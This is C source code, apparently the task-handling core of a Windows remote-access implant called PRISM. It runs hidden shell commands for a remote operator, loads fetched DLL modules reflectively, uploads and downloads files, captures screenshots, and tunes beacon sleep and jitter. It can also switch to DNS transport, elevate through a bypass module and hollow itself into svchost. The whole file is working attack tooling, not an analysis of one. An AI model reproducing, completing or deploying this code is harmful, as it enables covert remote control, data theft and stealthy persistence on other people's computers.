#include "../../include/prism.h"
#include <stdio.h>

static void send_result(TRANSPORT* t, PRISM_CONFIG* cfg, DWORD task_id,
                        RESULT_STATUS status, PBYTE data, DWORD data_len) {
    RESULT_HEADER hdr;
    memcpy(hdr.agent_id, cfg->agent_id, AGENT_ID_SIZE);
    hdr.task_id  = task_id;
    hdr.status   = status;
    hdr.data_len = data_len;
    t->send_result(t, &hdr, data);
}

static void task_shell(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id, PBYTE data, DWORD data_len) {
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE hReadPipe, hWritePipe;
    if (!CreatePipe(&hReadPipe, &hWritePipe, &sa, 0)) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"pipe failed", 11);
        return;
    }

    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = hWritePipe;
    si.hStdError  = hWritePipe;

    PROCESS_INFORMATION pi = { 0 };

    // Heap-allocate and bound the command — never stack-allocate MAX_TASK_DATA
    // (4 MB) on a 1 MB default Windows thread stack. Real shell commands are
    // short; anything longer is truncated to stay safe.
    char cmd[TASK_STACK_BUF];
    DWORD copy_len = min(data_len, (DWORD)(sizeof(cmd) - 1));
    memcpy(cmd, data, copy_len);
    cmd[copy_len] = '\0';

    DWORD cmdline_cap = (DWORD)sizeof(cmd) + 16;   // "cmd.exe /C " + null + slack
    char* cmdline = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, cmdline_cap);
    if (!cmdline) {
        CloseHandle(hWritePipe);
        CloseHandle(hReadPipe);
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"alloc failed", 12);
        return;
    }
    int n = _snprintf(cmdline, cmdline_cap, "cmd.exe /C %s", cmd);
    if (n < 0 || (DWORD)n >= cmdline_cap) cmdline[cmdline_cap - 1] = '\0';

    BOOL ok = CreateProcessA(NULL, cmdline, NULL, NULL, TRUE,
                             CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    HeapFree(GetProcessHeap(), 0, cmdline);
    CloseHandle(hWritePipe);

    // (Note on elevated-shell spawning: prism_get_elevated_token() returns
    // a duplicated High-IL primary token. Spawning a child with it from
    // this Medium-IL process via CreateProcessAsUserW requires
    // SeAssignPrimaryTokenPrivilege, which we don't have. We can call
    // the API but it AVs in SHCORE rather than failing cleanly. The
    // supported path for elevated child processes is the bypass module's
    // persistent elevated child (silent-default payload keeps a High-IL
    // cmd alive for ~25s); the implant talks to it over a named pipe
    // via the run_module "elev_pipe" module. The thread-level
    // ImpersonateLoggedOnUser from prism_maybe_adopt_elevated_token is
    // still useful for in-process API calls that honour thread tokens
    // (file access, registry, etc.) and stays in effect for the
    // current beacon iteration.)

    if (!ok) {
        CloseHandle(hReadPipe);
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"exec failed", 11);
        return;
    }

    WaitForSingleObject(pi.hProcess, 30000);

    // (Review #11) — ReadFile on a pipe blocks indefinitely if the writer
    // is alive but not producing data. We poll with PeekNamedPipe to
    // bound the wait, then bail once the child has exited and the pipe
    // is drained (or after a hard cap on idle time).
    DWORD total = 0, capacity = 4096;
    PBYTE output = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, capacity);
    DWORD bytes_read = 0;
    DWORD idle_ms = 0;
    const DWORD IDLE_BUDGET_MS = 3000;   // after process exit, give the pipe 3s to drain

    for (;;) {
        DWORD avail = 0;
        if (!PeekNamedPipe(hReadPipe, NULL, 0, NULL, &avail, NULL)) break;
        if (avail > 0) {
            if (total + avail + 1 > capacity) {
                if (!buf_grow(&capacity, &output, total + avail + 1)) {
                    HeapFree(GetProcessHeap(), 0, output);
                    CloseHandle(hReadPipe);
                    CloseHandle(pi.hProcess);
                    CloseHandle(pi.hThread);
                    send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"oom", 3);
                    return;
                }
            }
            DWORD to_read = capacity - total - 1;
            if (to_read > avail) to_read = avail;
            if (!ReadFile(hReadPipe, output + total, to_read, &bytes_read, NULL) || bytes_read == 0) break;
            total += bytes_read;
            idle_ms = 0;
            continue;
        }
        // Nothing to read. Are we done?
        DWORD wait = WaitForSingleObject(pi.hProcess, 100);
        if (wait == WAIT_OBJECT_0) {
            // Process exited. Drain remaining data; if none for IDLE_BUDGET_MS, stop.
            if (idle_ms == 0) idle_ms = 1; // start the post-exit clock
            if (idle_ms >= IDLE_BUDGET_MS) break;
            idle_ms += 100;
            continue;
        }
        // Process still running. Hard cap total wait at 30s.
        if (total > 0 && idle_ms >= 30000) break;
        idle_ms += 100;
    }

    CloseHandle(hReadPipe);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    send_result(t, cfg, task_id, RESULT_SUCCESS, output, total);
    HeapFree(GetProcessHeap(), 0, output);
}

static void task_load_module(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id, PBYTE data, DWORD data_len) {
    char mod_name[MAX_MODULE_NAME];
    DWORD name_len = min(data_len, MAX_MODULE_NAME - 1);
    memcpy(mod_name, data, name_len);
    mod_name[name_len] = '\0';

    if (loader_find(mod_name)) {
        send_result(t, cfg, task_id, RESULT_SUCCESS, (PBYTE)"already loaded", 14);
        return;
    }

    PBYTE dll_data = NULL;
    DWORD dll_size = 0;
    if (!t->fetch_module(t, mod_name, &dll_data, &dll_size) || !dll_data) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"fetch failed", 12);
        return;
    }

    LOADED_MODULE* mod = loader_reflective_load(dll_data, dll_size);
    HeapFree(GetProcessHeap(), 0, dll_data);

    if (!mod) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"load failed", 11);
        return;
    }

    loader_add(mod);
    send_result(t, cfg, task_id, RESULT_SUCCESS, (PBYTE)"loaded", 6);
}

static void task_run_module(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id, PBYTE data, DWORD data_len) {
    // Data format: <module_name>\0<args...>
    char mod_name[MAX_MODULE_NAME];
    DWORD name_end = 0;
    while (name_end < data_len && data[name_end] != '\0') name_end++;

    // Ensure the name is bounded and NUL-terminated before passing to loader_find,
    // which calls strcmp(). Without this, a missing NUL in the wire data makes
    // strcmp walk off the buffer.
    DWORD copy_len = min(name_end, (DWORD)(MAX_MODULE_NAME - 1));
    memcpy(mod_name, data, copy_len);
    mod_name[copy_len] = '\0';

    LOADED_MODULE* mod = loader_find(mod_name);
    if (!mod) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"not loaded", 10);
        return;
    }

    PBYTE args = (name_end + 1 < data_len) ? data + name_end + 1 : NULL;
    DWORD args_len = (name_end + 1 < data_len) ? data_len - name_end - 1 : 0;
    PBYTE output = NULL;
    DWORD output_len = 0;

    if (loader_call_module(mod, args, args_len, &output, &output_len)) {
        send_result(t, cfg, task_id, RESULT_SUCCESS, output, output_len);
    } else {
        if (output && output_len > 0)
            send_result(t, cfg, task_id, RESULT_ERROR, output, output_len);
        else
            send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"module error (no output)", 23);
    }

    if (output && mod->cleanup) mod->cleanup(output);
    loader_release(mod);
}

static void task_unload_module(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id, PBYTE data, DWORD data_len) {
    char mod_name[MAX_MODULE_NAME];
    DWORD name_len = min(data_len, MAX_MODULE_NAME - 1);
    memcpy(mod_name, data, name_len);
    mod_name[name_len] = '\0';

    loader_remove(mod_name);
    send_result(t, cfg, task_id, RESULT_SUCCESS, (PBYTE)"unloaded", 8);
}

static void task_pwd(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id) {
    char path[MAX_PATH];
    DWORD len = GetCurrentDirectoryA(MAX_PATH, path);
    send_result(t, cfg, task_id, RESULT_SUCCESS, (PBYTE)path, len);
}

static void task_cd(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id, PBYTE data, DWORD data_len) {
    char path[MAX_PATH];
    DWORD copy_len = min(data_len, (DWORD)(MAX_PATH - 1));
    memcpy(path, data, copy_len);
    path[copy_len] = '\0';

    if (SetCurrentDirectoryA(path))
        send_result(t, cfg, task_id, RESULT_SUCCESS, (PBYTE)"ok", 2);
    else
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"directory not found", 19);
}

static void task_file_list(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id, PBYTE data, DWORD data_len) {
    char path[MAX_PATH];
    DWORD copy_len = min(data_len, (DWORD)(MAX_PATH - 4));
    memcpy(path, data, copy_len);
    path[copy_len] = '\0';

    char pattern[MAX_PATH];
    wsprintfA(pattern, "%s\\*", path);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(pattern, &fd);
    if (hFind == INVALID_HANDLE_VALUE) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"directory not accessible", 25);
        return;
    }

    DWORD capacity = 4096, total = 0;
    PBYTE output = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, capacity);

    do {
        const char* type_str = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ? "[DIR]  " : "       ";
        char entry[512];
        DWORD entry_len = wsprintfA(entry, "%s%s  %lu bytes\r\n",
            type_str, fd.cFileName, fd.nFileSizeLow);

        if (total + entry_len + 1 > capacity) {
            if (!buf_grow(&capacity, &output, total + entry_len + 1)) {
                HeapFree(GetProcessHeap(), 0, output);
                FindClose(hFind);
                send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"oom", 3);
                return;
            }
        }
        memcpy(output + total, entry, entry_len);
        total += entry_len;
    } while (FindNextFileA(hFind, &fd));

    FindClose(hFind);
    send_result(t, cfg, task_id, RESULT_SUCCESS, output, total);
    HeapFree(GetProcessHeap(), 0, output);
}

static void task_download(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id, PBYTE data, DWORD data_len) {
    char path[MAX_PATH];
    DWORD copy_len = min(data_len, (DWORD)(MAX_PATH - 1));
    memcpy(path, data, copy_len);
    path[copy_len] = '\0';

    HANDLE hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"file not found", 14);
        return;
    }

    LARGE_INTEGER fsize;
    GetFileSizeEx(hFile, &fsize);
    DWORD read_size = (DWORD)min(fsize.QuadPart, (LONGLONG)MAX_TASK_DATA);

    PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, read_size);
    DWORD bytes_read = 0;
    ReadFile(hFile, buf, read_size, &bytes_read, NULL);
    CloseHandle(hFile);

    send_result(t, cfg, task_id, RESULT_SUCCESS, buf, bytes_read);
    HeapFree(GetProcessHeap(), 0, buf);
}

static void task_upload(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id, PBYTE data, DWORD data_len) {
    // Data format: <path>\0<file_data>
    DWORD path_end = 0;
    while (path_end < data_len && data[path_end] != '\0') path_end++;

    if (path_end >= data_len) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"missing path/data separator", 27);
        return;
    }

    char path[MAX_PATH];
    DWORD copy_len = min(path_end, (DWORD)(MAX_PATH - 1));
    memcpy(path, data, copy_len);
    path[copy_len] = '\0';

    PBYTE file_data = data + path_end + 1;
    DWORD file_size = data_len - path_end - 1;

    HANDLE hFile = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"cannot create file", 18);
        return;
    }

    DWORD written = 0;
    WriteFile(hFile, file_data, file_size, &written, NULL);
    CloseHandle(hFile);

    char result[256];
    int len = wsprintfA(result, "wrote %lu bytes to %s", written, path);
    send_result(t, cfg, task_id, RESULT_SUCCESS, (PBYTE)result, len);
}

static void task_screenshot(PRISM_CONFIG* cfg, TRANSPORT* t, DWORD task_id) {
    int width  = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);

    DWORD row_size   = ((DWORD)width * 3 + 3) & ~3;  // BMP rows are 4-byte aligned
    DWORD pixel_size = row_size * height;
    DWORD header_size = 54;  // 14 (BITMAPFILEHEADER) + 40 (BITMAPINFOHEADER)
    DWORD total_size  = header_size + pixel_size;

    if (total_size > MAX_TASK_DATA) {
        send_result(t, cfg, task_id, RESULT_ERROR, (PBYTE)"screen resolution too large", 27);
        return;
    }

    HDC screenDC = GetDC(NULL);
    HDC memDC = CreateCompatibleDC(screenDC);
    HBITMAP hBmp = CreateCompatibleBitmap(screenDC, width, height);

    HGDIOBJ old = SelectObject(memDC, hBmp);
    BitBlt(memDC, 0, 0, width, height, screenDC, 0, 0, SRCCOPY);

    PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, total_size);

    // Write BMP file header as raw bytes to avoid struct packing ambiguity
    buf[0] = 'B'; buf[1] = 'M';
    *(DWORD*)(buf + 2)  = total_size;    // bfSize
    *(DWORD*)(buf + 6)  = 0;             // reserved1 + reserved2
    *(DWORD*)(buf + 10) = header_size;   // bfOffBits

    // BITMAPINFOHEADER (naturally aligned, safe to use as struct)
    BITMAPINFOHEADER bih = { 0 };
    bih.biSize        = sizeof(BITMAPINFOHEADER);
    bih.biWidth       = width;
    bih.biHeight      = height;
    bih.biPlanes      = 1;
    bih.biBitCount    = 24;
    bih.biCompression = BI_RGB;
    bih.biSizeImage   = pixel_size;
    memcpy(buf + 14, &bih, sizeof(bih));

    GetDIBits(memDC, hBmp, 0, height, buf + header_size,
              (BITMAPINFO*)&bih, DIB_RGB_COLORS);

    SelectObject(memDC, old);
    DeleteObject(hBmp);
    DeleteDC(memDC);
    ReleaseDC(NULL, screenDC);

    send_result(t, cfg, task_id, RESULT_SUCCESS, buf, total_size);
    HeapFree(GetProcessHeap(), 0, buf);
}

void task_process(PRISM_CONFIG* cfg, TRANSPORT* t, TASK_HEADER* task, PBYTE data) {
    switch (task->task_type) {
    case TASK_NOP:
        break;

    case TASK_SHELL:
        task_shell(cfg, t, task->task_id, data, task->data_len);
        break;

    case TASK_LOAD_MODULE:
        task_load_module(cfg, t, task->task_id, data, task->data_len);
        break;

    case TASK_RUN_MODULE:
        task_run_module(cfg, t, task->task_id, data, task->data_len);
        break;

    case TASK_UNLOAD_MODULE:
        task_unload_module(cfg, t, task->task_id, data, task->data_len);
        break;

    case TASK_SET_SLEEP:
        if (task->data_len >= sizeof(DWORD))
            cfg->sleep_ms = *(DWORD*)data;
        send_result(t, cfg, task->task_id, RESULT_SUCCESS, NULL, 0);
        break;

    case TASK_SET_JITTER:
        if (task->data_len >= sizeof(DWORD))
            cfg->jitter_pct = *(DWORD*)data;
        send_result(t, cfg, task->task_id, RESULT_SUCCESS, NULL, 0);
        break;

    case TASK_EXIT:
        cfg->running = FALSE;
        send_result(t, cfg, task->task_id, RESULT_SUCCESS, NULL, 0);
        break;

    case TASK_SYSINFO: {
        /* TASK_SYSINFO is a convenience opcode that dispatches to the
         * "sysinfo" core module through the unified module path.  The
         * module must have been registered — either built into the
         * implant core via --core-modules=sysinfo, or fetched earlier
         * with TASK_LOAD_MODULE.  We synthesise the
         * "<module_name>\0[args...]" buffer that task_run_module expects. */
        DWORD  args_cap = (data && task->data_len > 0) ? task->data_len : 0;
        PBYTE  mod_buf  = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                                           MAX_MODULE_NAME + args_cap + 1);
        if (!mod_buf) {
            send_result(t, cfg, task->task_id, RESULT_ERROR,
                        (PBYTE)"alloc failed", 12);
            break;
        }
        DWORD mod_len = (DWORD)wsprintfA((char*)mod_buf, "sysinfo") + 1;
        if (args_cap) {
            memcpy(mod_buf + mod_len, data, args_cap);
            mod_len += args_cap;
        }
        task_run_module(cfg, t, task->task_id, mod_buf, mod_len);
        HeapFree(GetProcessHeap(), 0, mod_buf);
        break;
    }

    case TASK_SWITCH_TRANSPORT:
        if (task->data_len >= sizeof(DWORD)) {
            DWORD new_transport = *(DWORD*)data;
            if (new_transport <= TRANSPORT_DNS)
                cfg->active_transport = (TRANSPORT_TYPE)new_transport;
        }
        send_result(t, cfg, task->task_id, RESULT_SUCCESS, NULL, 0);
        break;

    case TASK_ELEVATE:
        task_run_module(cfg, t, task->task_id, data, task->data_len);
        break;

    case TASK_DEPLOY: {
        // Data format: <hollow_target>\0<pe_bytes>
        // Receives the full implant PE, hollows it into the specified target process.
        // If no target specified, uses "svchost".
        char target_name[64] = "svchost";
        PBYTE pe_data = data;
        DWORD pe_size = task->data_len;

        if (data && task->data_len > 0) {
            DWORD name_end = 0;
            while (name_end < task->data_len && data[name_end] != '\0') name_end++;
            if (name_end < task->data_len - 1) {
                DWORD copy = min(name_end, sizeof(target_name) - 1);
                memcpy(target_name, data, copy);
                target_name[copy] = '\0';
                pe_data = data + name_end + 1;
                pe_size = task->data_len - name_end - 1;
            }
        }

        DWORD child_pid = 0;
        if (runpe_hollow(pe_data, pe_size, target_name, &child_pid)) {
            char result[128];
            int len = wsprintfA(result, "deployed into %s (PID %lu)", target_name, child_pid);
            send_result(t, cfg, task->task_id, RESULT_SUCCESS, (PBYTE)result, len);
        } else {
            send_result(t, cfg, task->task_id, RESULT_ERROR, (PBYTE)"deploy failed", 13);
        }
        break;
    }

    case TASK_UPLOAD:
        task_upload(cfg, t, task->task_id, data, task->data_len);
        break;

    case TASK_DOWNLOAD:
        task_download(cfg, t, task->task_id, data, task->data_len);
        break;

    case TASK_SCREENSHOT:
        task_screenshot(cfg, t, task->task_id);
        break;

    case TASK_FILE_LIST:
        task_file_list(cfg, t, task->task_id, data, task->data_len);
        break;

    case TASK_PWD:
        task_pwd(cfg, t, task->task_id);
        break;

    case TASK_CD:
        task_cd(cfg, t, task->task_id, data, task->data_len);
        break;

    default:
        send_result(t, cfg, task->task_id, RESULT_ERROR, (PBYTE)"unknown task", 12);
        break;
    }
}
